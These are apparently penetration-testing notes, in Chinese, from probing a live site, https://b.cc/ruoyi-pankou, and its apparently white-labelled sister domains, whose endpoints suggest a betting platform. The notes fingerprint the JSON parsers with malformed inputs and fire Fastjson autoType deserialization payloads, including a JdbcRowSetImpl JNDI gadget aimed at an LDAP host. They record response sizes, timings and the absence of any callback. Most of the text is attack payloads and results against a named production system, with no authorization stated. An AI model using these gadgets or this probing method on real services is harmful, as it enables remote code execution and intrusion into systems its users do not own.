实测目标：https://b.cc/ruoyi-pankou（白标族 0001b~0009b.cc 共用后端）

1) 外层（Spring MVC @RequestBody EncryptedRequest）畸形 JSON → 明文回显：
{"msg":"JSON parse error: ... nested exception is com.fasterxml.jackson.core.JsonParseException: Unexpected character ('}' (code 125)) ... at [Source: (org.springframework.util.StreamUtils$NonClosingInputStream); line: 1, column: 460]","code":500}
→ Jackson，且异常类名回显（低危信息泄露）。

2) 内层（AES 解密后的业务明文）语法分叉（13 个接口一致）：
- /pggame/games：{"token":JWT} → 200/56384B；{'token':JWT}、{"token":JWT,}、{token:JWT}、NaN → 400/108B「获取失败」
- /pkuser/getInfo：基线 200/812B；四类 Fastjson 语法 → 401/108B
- 其余 colorful/list、zzgl/zzlist、balance/balance、bettype/list、odds/list、message/list、recharge/list、withdraw/list、userukey/list、kjrecord/list、qrcode/getCzukey 同型
→ 内层不是 Fastjson。
- 例外 /telegram/login：无 initData 对照（合法 JSON→500 NPE / 解析失败→400）显示 {'x':'y'} 与 {"x":"y",} 解析成功、{x:"y"} 解析失败 → 宽松 Jackson（ALLOW_SINGLE_QUOTES+ALLOW_TRAILING_COMMA），非 Fastjson。

3) autoType 载荷（合法信封 + 合法 JWT）：
- {"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://10.255.255.1:389/x","autoCommit":true}}
- {"@type":"java.net.InetAddress","val":"example.com"}
- {"@type":"java.lang.Exception","@type":"com.alibaba.fastjson.JSONException"}
- 嵌套 @type
结果：getInfo/zzgl/games 回显字节数 812/108/56384 与基线完全一致；时延中位数 1945ms vs 1951ms；无 DNS/TCP 回连。

4) 响应侧 Fastjson 实证：/pksystem/version（{} 明文即可）解密后 data 恒含 "params":{"@type":"java.util.HashMap"}（10/10，364B）→ Fastjson SerializerFeature.WriteClassName。

5) 通道限制：POST 仅收 application/json；text/plain、form、xml、无 CT → 500 "Content type ... not supported"；直接发明文 → NullPointerException 500；GET /pkBetDeal/loadExpect 对任意 ywmc（含 @type）恒 200 空体。

6) 旁支：/login/validLogin 错误响应 encryptedResp 148B（base64→84B，非 16 倍数）用请求 key/iv 解不出，登录错误分支响应加密与其它接口不同。